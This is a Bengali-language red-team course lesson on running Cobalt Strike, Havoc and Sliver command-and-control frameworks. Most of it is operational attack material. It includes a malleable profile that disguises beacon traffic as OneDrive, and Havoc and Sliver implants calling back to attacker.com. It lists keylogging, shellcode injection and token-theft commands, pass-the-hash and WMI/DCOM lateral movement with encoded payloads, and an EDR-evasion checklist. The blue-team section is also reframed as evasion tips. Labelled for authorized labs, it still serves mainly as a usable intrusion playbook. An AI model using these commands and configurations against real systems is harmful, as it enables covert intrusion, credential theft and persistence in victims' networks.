# ক্লাস ১৬: Cobalt Strike & Havoc C2 — Profiles, BOF, Lateral Movement, EDR Bypass 🎯

> **লেভেল:** Elite | **সময়:** ১০ ঘণ্টা | **পূর্বশর্ত:** Windows, networking, Class-14/15

> ⚠️ **শুধুমাত্র authorized Red Team engagements ও lab-এ।**

---

## 🎯 এই ক্লাসে যা শিখব

- C2 (Command & Control) frameworks কী ও কীভাবে কাজ করে
- Cobalt Strike architecture: Teamserver, Beacon, Listener, Profile
- Malleable C2 profiles — traffic obfuscation
- Beacon Object Files (BOF) — in-memory execution
- Havoc Framework — open-source Cobalt Strike alternative
- Sliver C2 — Go-based modern C2
- Lateral movement techniques (Pass-the-Hash, WMI, PSExec)
- EDR bypass with C2 beacons
- Detection & defense perspective

---

## 🏗️ C2 Architecture Overview

```
C2 Framework Components:
┌──────────────────────────────────────────────────────┐
│                    RED TEAM OPERATOR                   │
│                         │                              │
│              ┌──────────▼──────────┐                  │
│              │    C2 TEAMSERVER    │  ← Operator UI   │
│              │  (attacker machine) │                   │
│              └──────────┬──────────┘                  │
│                         │ HTTPS/DNS/SMB                │
│              ┌──────────▼──────────┐                  │
│              │     REDIRECTOR      │  ← Domain fronting│
│              │  (cloud CDN/AWS)    │    Hides real IP  │
│              └──────────┬──────────┘                  │
│                         │                              │
│       ┌─────────────────▼─────────────────┐           │
│       │         VICTIM NETWORK            │           │
│       │   [beacon]   [beacon]   [beacon]  │           │
│       │   (host A)   (host B)   (host C)  │           │
│       └───────────────────────────────────┘           │
└──────────────────────────────────────────────────────┘

Beacon call-home intervals:
- HTTP/HTTPS: periodic callbacks (e.g., every 60s)
- DNS: DNS TXT queries carry commands (slow but stealthy)
- SMB pipe: lateral movement via named pipes (no network!)
- TCP: direct TCP C2 (internal pivoting)
```

---

## 🎭 Cobalt Strike Malleable C2 Profiles

```
# ═══════════════════════════════════════════════
# MALLEABLE C2 PROFILE — Traffic Disguise
# ═══════════════════════════════════════════════
# Profile makes Beacon traffic look like legitimate
# software (Amazon, Slack, OneDrive, etc.)

# Example: OneDrive-like profile (excerpt)
set sleeptime "60000";          # 60 second beacon interval
set jitter "20";                # 20% jitter (randomize timing)
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64)
               AppleWebKit/537.36 (KHTML, like Gecko)
               Chrome/121.0.0.0 Safari/537.36";

http-get {
    set uri "/sync/v2.0/drives/me/items/BEACON_ID/content";

    client {
        header "Accept" "text/html,application/xhtml+xml";
        header "Accept-Language" "en-US,en;q=0.9";
        header "Accept-Encoding" "gzip, deflate, br";
        header "Connection" "keep-alive";
        header "Host" "onedrive.live.com";

        # Beacon ID in cookie (looks like OneDrive session):
        metadata {
            base64url;
            prepend "CkTst=";
            header "Cookie";
        }
    }

    server {
        header "Content-Type" "application/octet-stream";
        header "X-RequestID" "abc123";

        # Beacons data hidden in response body:
        output {
            base64url;
            print;
        }
    }
}

http-post {
    set uri "/sync/v2.0/drives/me/items/BEACON_ID/content";

    client {
        header "Content-Type" "application/octet-stream";

        id {
            base64url;
            prepend "CkTst=";
            header "Cookie";
        }

        output {
            base64url;
            print;
        }
    }
}

# Verify profile with c2lint:
# ./c2lint amazon.profile

# Load profile when starting teamserver:
# ./teamserver <IP> <password> amazon.profile
```

---

## 📦 Beacon Object Files (BOF)

```c
// ═══════════════════════════════════════════════
// BOF = Beacon Object File
// Execute C code INSIDE the beacon process
// (no new process = much stealthier!)
// ═══════════════════════════════════════════════

// Cobalt Strike has a BOF API: BeaconOutput, BeaconPrintf, etc.
// BOFs are position-independent COFF objects

// Example BOF: whoami (calls GetUserName without spawning process)
#include <windows.h>
#include "beacon.h"  // CS BOF API

// Cobalt Strike dynamic-resolution macros:
DECLSPEC_IMPORT WINBASEAPI BOOL WINAPI KERNEL32$GetUserNameA(LPSTR, LPDWORD);

void go(char *args, int len) {
    char username[256];
    DWORD size = sizeof(username);

    if (KERNEL32$GetUserNameA(username, &size)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[*] User: %s\n", username);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetUserNameA failed: %lu\n", GetLastError());
    }
}

// BOF: Process listing (no net process spawning):
DECLSPEC_IMPORT WINBASEAPI HANDLE WINAPI KERNEL32$CreateToolhelp32Snapshot(DWORD, DWORD);
DECLSPEC_IMPORT WINBASEAPI BOOL WINAPI KERNEL32$Process32First(HANDLE, LPPROCESSENTRY32);
DECLSPEC_IMPORT WINBASEAPI BOOL WINAPI KERNEL32$Process32Next(HANDLE, LPPROCESSENTRY32);
DECLSPEC_IMPORT WINBASEAPI BOOL WINAPI KERNEL32$CloseHandle(HANDLE);

void go(char *args, int len) {
    HANDLE snap = KERNEL32$CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe = {0};
    pe.dwSize = sizeof(pe);

    BeaconPrintf(CALLBACK_OUTPUT, "%-10s  %s\n", "PID", "NAME");
    BeaconPrintf(CALLBACK_OUTPUT, "%-10s  %s\n", "---", "----");

    if (KERNEL32$Process32First(snap, &pe)) {
        do {
            BeaconPrintf(CALLBACK_OUTPUT, "%-10d  %s\n",
                pe.th32ProcessID, pe.szExeFile);
        } while (KERNEL32$Process32Next(snap, &pe));
    }
    KERNEL32$CloseHandle(snap);
}
```

```bash
# Compile BOF:
x86_64-w64-mingw32-gcc -o whoami.o -c whoami.c \
    -masm=intel \
    -Wall -I . \
    -DBOF

# Load in Cobalt Strike:
# beacon> inline-execute /path/to/whoami.o

# Or use TrustedSec's BOF Collection:
git clone https://github.com/trustedsec/CS-Situational-Awareness-BOF
# beacon> inline-execute /path/to/enumLocalSessions.o
```

---

## 🦅 Havoc Framework (Open-Source C2)

```bash
# ═══════════════════════════════════════════════
# HAVOC — Modern open-source C2 (alternative to CS)
# github.com/HavocFramework/Havoc
# ═══════════════════════════════════════════════

# 1. Install dependencies:
sudo apt install -y golang git cmake \
    libssl-dev libz-dev mingw-w64 nasm

# 2. Clone and build:
git clone https://github.com/HavocFramework/Havoc
cd Havoc
make teamserver-build
make client-build

# 3. Start Teamserver:
cd teamserver
sudo ./teamserver server --profile ./profiles/havoc.yaotl -v

# Havoc profile (havoc.yaotl):
Teamserver {
    Host = "0.0.0.0"
    Port = 40056
    Build {
        Compiler64 = "/usr/bin/x86_64-w64-mingw32-gcc"
    }
}

Listeners {
    Http {
        Name = "http-listener"
        Hosts = ["attacker.com"]
        HostBind = "0.0.0.0"
        PortBind = 443
        Secure = true
        UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
        Uris = ["/news", "/update", "/api/v2"]
        Headers = [
            "Content-type: text/html; charset=UTF-8",
            "Cache-Control: no-cache, no-store",
        ]
    }
}

# 4. Connect with Havoc Client:
./Havoc client

# 5. Generate Demon (Havoc's beacon):
# Listeners → New Listener → Configure
# Payload → Generate → Windows EXE/DLL/Shellcode

# 6. Commands in Havoc console:
shell whoami
shell net user
screenshot
keylog start
inject <pid> <shellcode>
token steal <pid>
lateral-move psexec <target> <service> <payload>
pivote socks5 1080    # SOCKS5 proxy through compromised host
```

---

## 🐍 Sliver C2 (Go-based)

```bash
# ═══════════════════════════════════════════════
# SLIVER — BishopFox's open-source C2
# Supports mTLS, WireGuard, HTTP, DNS transports
# ═══════════════════════════════════════════════

# Install:
curl https://sliver.sh/install | sudo bash

# Start Sliver server:
sliver-server

# Sliver console commands:
sliver > generate --mtls attacker.com:8888 \
            --os windows \
            --arch amd64 \
            --format exe \
            --save /tmp/implant.exe

# Start MTLS listener:
sliver > mtls --lport 8888

# After beacon connects:
sliver > sessions
sliver > use <session-id>
sliver (session) > info
sliver (session) > whoami
sliver (session) > ps
sliver (session) > upload /tmp/tool.exe C:\\Users\\Public\\tool.exe
sliver (session) > download C:\\Users\\user\\secret.txt /tmp/
sliver (session) > execute-shellcode --pid <pid> /tmp/shellcode.bin
sliver (session) > pivote start --bind 127.0.0.1 --lport 1080  # SOCKS5
sliver (session) > getsystem   # PrivEsc
```

---

## ↔️ Lateral Movement Techniques

```bash
# ═══════════════════════════════════════════════
# LATERAL MOVEMENT — from beacon
# ═══════════════════════════════════════════════

# 1. Pass-the-Hash (PTH) with Impacket:
# Dump hashes first (via Mimikatz/secretsdump):
python3 impacket/secretsdump.py \
    DOMAIN/Administrator@192.168.1.10 \
    -hashes :<NT_HASH>

# PTH with psexec:
python3 impacket/psexec.py \
    DOMAIN/Administrator@192.168.1.20 \
    -hashes :<NT_HASH>

# 2. WMI Lateral Movement:
python3 impacket/wmiexec.py \
    DOMAIN/Administrator@192.168.1.20 \
    -hashes :<NT_HASH> \
    "powershell -enc <base64_payload>"

# 3. Cobalt Strike lateral movement:
# beacon> jump psexec <target> <listener>      # SMB
# beacon> jump winrm <target> <listener>       # WinRM
# beacon> jump wmi <target> <listener>         # WMI
# beacon> remote-exec psexec <target> <cmd>    # Execute command

# 4. SMB via Named Pipes (stealthy):
# Cobalt Strike spawns SMB beacon:
# beacon> link <target>     # Connect to SMB beacon via named pipe
# No new network connections!

# 5. DCOM Lateral Movement:
$com = [activator]::CreateInstance([type]::GetTypeFromProgID(
    "MMC20.Application", "192.168.1.20"))
$com.Document.ActiveView.ExecuteShellCommand(
    "cmd.exe", $null, "/c powershell -enc BASE64PAYLOAD", "7")
```

---

## 🔍 Detection & Defense (Blue Team View)

```bash
# What defenders look for:
# 1. Beacon timing regularity (network flows every N seconds)
#    → Use high jitter (50-80%) in profile

# 2. Long-lived HTTPS connections to unknown hosts
#    → Use domain fronting, legitimate CDN IPs

# 3. Process injection indicators:
#    → VirtualAllocEx + WriteProcessMemory + CreateRemoteThread
#    → Cross-process memory writes

# 4. Suspicious parent-child process relationships:
#    → svchost.exe spawning cmd.exe
#    → winword.exe spawning powershell.exe

# 5. BOF/shellcode: RX memory in non-module regions
#    → Get-InjectedThread.ps1 (PowerSploit)
#    → BeaconEye, Moneta (memory scanners)

# 6. Named pipe indicators:
#    → Non-standard pipe names
#    → psexesvc, mojo, chrome.xxxx (CS defaults — change them!)

# 7. SIGMA rules for Cobalt Strike:
#    github.com/SigmaHQ/sigma → CS-specific rules

# Defense evasion checklist:
# ✓ Custom malleable profile (not default)
# ✓ Change pipe names, named mutexes
# ✓ Process injection into same-arch, legitimate processes
# ✓ Sleep encryption enabled
# ✓ Spawnto set to legitmate binary
# ✓ Domain fronting for C2 traffic
# ✓ HTTPS with valid TLS certificate
```

---

## ✅ চেকলিস্ট

- [ ] Havoc teamserver ও client lab-এ setup করেছি
- [ ] Sliver C2 install করে implant generate করেছি
- [ ] Malleable C2 profile Amazon/Slack clone তৈরি করেছি
- [ ] Simple BOF (whoami) লিখে compile ও execute করেছি
- [ ] PTH দিয়ে lateral movement demonstrate করেছি
- [ ] WMI diya lateral movement করেছি
- [ ] Named pipe SMB beacon concept বুঝেছি
- [ ] Jitter ও sleep encryption বুঝেছি
